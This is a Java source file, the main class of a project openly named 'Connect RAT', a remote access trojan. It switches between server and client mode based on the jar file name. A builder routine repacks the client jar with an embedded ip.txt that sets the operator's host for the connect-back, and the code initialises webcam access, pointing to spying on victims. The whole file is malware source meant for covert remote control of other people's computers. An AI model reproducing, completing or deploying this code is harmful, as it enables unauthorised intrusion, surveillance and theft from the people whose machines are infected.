package br.com.introcdc.connect;
/*
 * Written by IntroCDC, Bruno Coêlho at 15/01/2025 - 16:29
 */

import br.com.introcdc.connect.client.ConnectClient;
import br.com.introcdc.connect.client.components.ClientFileComponents;
import br.com.introcdc.connect.server.ConnectServer;
import com.github.sarxos.webcam.Webcam;

import java.io.*;
import java.util.concurrent.TimeUnit;
import java.util.zip.ZipEntry;
import java.util.zip.ZipInputStream;
import java.util.zip.ZipOutputStream;

public class Connect {

    public static final String VERSION = "2.0.0";
    public static final String NAME = "Connect RAT";

    public static String IP = "127.0.0.1";
    public static final int PORT = 12345;
    public static String FOLDER = "";

    public static void main(String[] args) {
        updateRegister(args.length == 1 ? args[0] : null);
        if (!ClientFileComponents.getFileName().equalsIgnoreCase("ConnectServer.jar")) {
            ConnectClient.startClient(args.length > 0);
        } else {
            ConnectServer.startServer();
        }
    }

    public static void updateRegister(String ip) {
        try {
            System.setProperty("org.slf4j.simpleLogger.log.com.github.sarxos.webcam", "ERROR");
            Webcam.getDefault();
        } catch (Exception ignored) {
        }

        if (ip != null) {
            IP = ip;
        } else if ((ip = readJar()) != null) {
            IP = ip;
        }
    }

    public static boolean saveJar(File jarFile, String ip) {
        try {
            File newJar = new File("connect/Connect.jar");
            try (ZipInputStream zis = new ZipInputStream(new FileInputStream(jarFile));
                 ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(newJar))) {

                ZipEntry entry;
                while ((entry = zis.getNextEntry()) != null) {
                    zos.putNextEntry(new ZipEntry(entry.getName()));
                    if (!entry.isDirectory()) {
                        byte[] buffer = new byte[1024];
                        int len;
                        while ((len = zis.read(buffer)) > 0) {
                            zos.write(buffer, 0, len);
                        }
                    }
                    zos.closeEntry();
                }

                String newFileName = "ip.txt";
                zos.putNextEntry(new ZipEntry(newFileName));
                zos.write(ip.getBytes());
                zos.closeEntry();
            }
            return true;
        } catch (Exception ignored) {
        }
        return false;
    }

    public static String readJar() {
        try (InputStream is = Connect.class.getResourceAsStream("/ip.txt")) {
            if (is != null) {
                try (BufferedReader reader = new BufferedReader(new InputStreamReader(is))) {
                    String line;
                    while ((line = reader.readLine()) != null) {
                        return line;
                    }
                }
            }
        } catch (Exception ignored) {
        }
        return null;
    }

    public static void log(String message) {
        System.out.println(message);
    }

    public static int DELAY = 100;
    public static TimeUnit DELAY_TYPE = TimeUnit.MILLISECONDS;

}
